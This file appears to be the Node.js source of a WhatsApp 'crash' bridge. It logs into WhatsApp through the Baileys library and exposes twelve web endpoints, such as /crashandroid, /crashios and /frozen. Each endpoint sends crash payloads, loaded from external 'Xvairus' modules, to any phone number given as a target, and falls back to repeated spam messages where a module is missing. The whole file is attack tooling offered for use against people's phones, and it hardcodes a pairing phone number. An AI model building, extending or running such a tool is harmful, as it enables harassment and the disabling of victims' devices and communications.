const express = require('express');
const { default: makeWASocket, useMultiFileAuthState } = require('@whiskeysockets/baileys');
const fs = require('fs');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000;

let sock = null;
let isConnected = false;

// رقم واتساب الـ API الوسيط (حط رقمك هنا)
const BRIDGE_PHONE = '201006443291'; // ⚠️ غير الرقم ده

// ======================== تحميل ملفات Xvairus من مجلد 69 ========================
const Xvairus = {};
const xvairusPath = path.join(__dirname, '69');

if (fs.existsSync(xvairusPath)) {
    for (let i = 1; i <= 12; i++) {
        try {
            const filePath = path.join(xvairusPath, `Xvairus${i}.js`);
            if (fs.existsSync(filePath)) {
                Xvairus[`xvairus${i}`] = require(filePath);
            }
        } catch(e) {}
    }
}

// Payloads افتراضية
const defaultPayloads = {
    1: '🔥 XVAIRUS 1 🔥', 2: '💀 XVAIRUS 2 💀', 3: '⚡ XVAIRUS 3 ⚡',
    4: '❄️ FROZEN ❄️', 5: '🍎 IOS 1 🍎', 6: '📱 IOS 2 📱',
    7: '💥 HARD 💥', 8: '🔫 FINAL 🔫', 9: '👑 PREM 1 👑',
    10: '⭐ PREM 2 ⭐', 11: '💎 PREM 3 💎', 12: '🏆 PREM 4 🏆'
};

async function connectToWhatsApp() {
    const { state, saveCreds } = await useMultiFileAuthState('./auth_bridge');
    sock = makeWASocket({
        auth: state,
        printQRInTerminal: false,
        browser: ['VAIRUS BRIDGE', 'Chrome', '120.0.0']
    });

    sock.ev.on('connection.update', async (update) => {
        const { connection } = update;
        if (connection === 'open') {
            isConnected = true;
            console.log('✅ الوسيط متصل بواتساب!');
        }
        if (connection === 'close') {
            isConnected = false;
            setTimeout(connectToWhatsApp, 5000);
        }
    });
    sock.ev.on('creds.update', saveCreds);
    
    // طلب Pairing Code
    if (!sock.authState.creds.registered) {
        const code = await sock.requestPairingCode(BRIDGE_PHONE);
        console.log(`🔑 رمز الاقتران: ${code}`);
    }
}

connectToWhatsApp();

const executeCrash = async (target, num, res) => {
    if (!target) return res.status(400).json({ error: 'target required' });
    if (!isConnected) return res.status(503).json({ error: 'Not connected' });
    
    try {
        const to = target.includes('@') ? target : `${target}@s.whatsapp.net`;
        if (Xvairus[`xvairus${num}`]) {
            await Xvairus[`xvairus${num}`].execute(to, sock);
        } else {
            for (let i = 0; i < 5; i++) {
                await sock.sendMessage(to, { text: defaultPayloads[num] });
            }
        }
        res.json({ success: true, message: `Crash ${num} sent to ${target}` });
    } catch(e) {
        res.status(500).json({ error: e.message });
    }
};

// 12 أمر كراش
app.get('/xvairus', (req, res) => executeCrash(req.query.target, 1, res));
app.get('/xcrash', (req, res) => executeCrash(req.query.target, 2, res));
app.get('/crashandroid', (req, res) => executeCrash(req.query.target, 3, res));
app.get('/frozen', (req, res) => executeCrash(req.query.target, 4, res));
app.get('/crashios', (req, res) => executeCrash(req.query.target, 5, res));
app.get('/vairusios', (req, res) => executeCrash(req.query.target, 6, res));
app.get('/xhardvairus', (req, res) => executeCrash(req.query.target, 7, res));
app.get('/xfinal', (req, res) => executeCrash(req.query.target, 8, res));
app.get('/xpairvairus', (req, res) => executeCrash(req.query.target, 9, res));
app.get('/xalhokam', (req, res) => executeCrash(req.query.target, 10, res));
app.get('/xcrasvx', (req, res) => executeCrash(req.query.target, 11, res));
app.get('/xhard', (req, res) => executeCrash(req.query.target, 12, res));

app.get('/status', (req, res) => {
    res.json({ status: isConnected ? 'connected' : 'disconnected', commands: 12 });
});

app.listen(PORT, () => console.log(`✅ Bridge on port ${PORT}`));